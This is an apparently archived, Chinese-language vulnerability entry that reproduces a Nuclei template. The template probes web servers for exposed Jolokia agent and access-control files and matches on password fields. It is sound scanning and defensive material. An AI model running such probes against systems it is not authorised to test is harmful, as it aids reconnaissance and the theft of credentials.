---
title: 'jolokia-config-exposure: Jolokia Configuration - Exposure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Jolokia
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/jolokia-config-exposure.yaml
biupoc_url: https://poc.biu.life/ti/QkG2kiYPyIegTWrKa2LPf7KsuDNDmuG5ILRqNQarw6jmoukBqKishaKFLoBpICM43ZZEiTzhLTVhtRHYOQ-SEEawNIc
references:
- https://pentest-tools.com/vulnerabilities-exploits/jolokia-configuration-exposure_28499
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://jolokia.org/
- https://jolokia.org/reference/html/manual/agents.html
- https://securityaffairs.com/73899/hacking/jolokia-flaws.html
- https://cve.imfht.com/poc_detail/fa0781dfaf072d1d8fb7f87bc971b546736d5884
---

# jolokia-config-exposure: Jolokia Configuration - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QkG2kiYPyIegTWrKa2LPf7KsuDNDmuG5ILRqNQarw6jmoukBqKishaKFLoBpICM43ZZEiTzhLTVhtRHYOQ-SEEawNIc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Jolokia
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected exposed Jolokia configuration files (jolokia-agent.properties and jolokia-access.xml). Exposure of these files could have revealed sensitive agent configuration, authentication credentials, or access control policies (CORS, allowed MBeans).

## PoC

```yaml
id: jolokia-config-exposure

info:
  name: Jolokia Configuration - Exposure
  author: theamanrawat
  severity: medium
  description: |
    Detected exposed Jolokia configuration files (jolokia-agent.properties and jolokia-access.xml). Exposure of these files could have revealed sensitive agent configuration, authentication credentials, or access control policies (CORS, allowed MBeans).
  reference:
    - https://jolokia.org/reference/html/agents.html
    - https://docs.microfocus.com/doc/388/24.3/confjolokia
  metadata:
    verified: false
    max-request: 4
  tags: config,exposure,jolokia,jmx,devops,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jolokia-agent.properties"
      - "{{BaseURL}}/jolokia-access.xml"
      - "{{BaseURL}}/WEB-INF/classes/jolokia-agent.properties"
      - "{{BaseURL}}/WEB-INF/classes/jolokia-access.xml"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "host=", "port=", "protocol=", "password=") || contains_all(body, "<restrict>", "<remote>", "<host>", "<mbean>")'
        condition: and
# digest: 4b0a00483046022100914447a3dec37b4dc6c9f41bc67ce404cce66243398c2b9b5d767e9bcab2dec4022100e558438fd9bf56f4c198edbf3aa9e1180f7bdff8df532df339fa00997e8005fb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_jolokia-config-exposure-jolokia-configuration-exposure.yaml`](../../pocs/2026/2026_jolokia-config-exposure-jolokia-configuration-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/jolokia-config-exposure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/jolokia-configuration-exposure_28499
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://jolokia.org/
- https://jolokia.org/reference/html/manual/agents.html
- https://securityaffairs.com/73899/hacking/jolokia-flaws.html
- https://cve.imfht.com/poc_detail/fa0781dfaf072d1d8fb7f87bc971b546736d5884
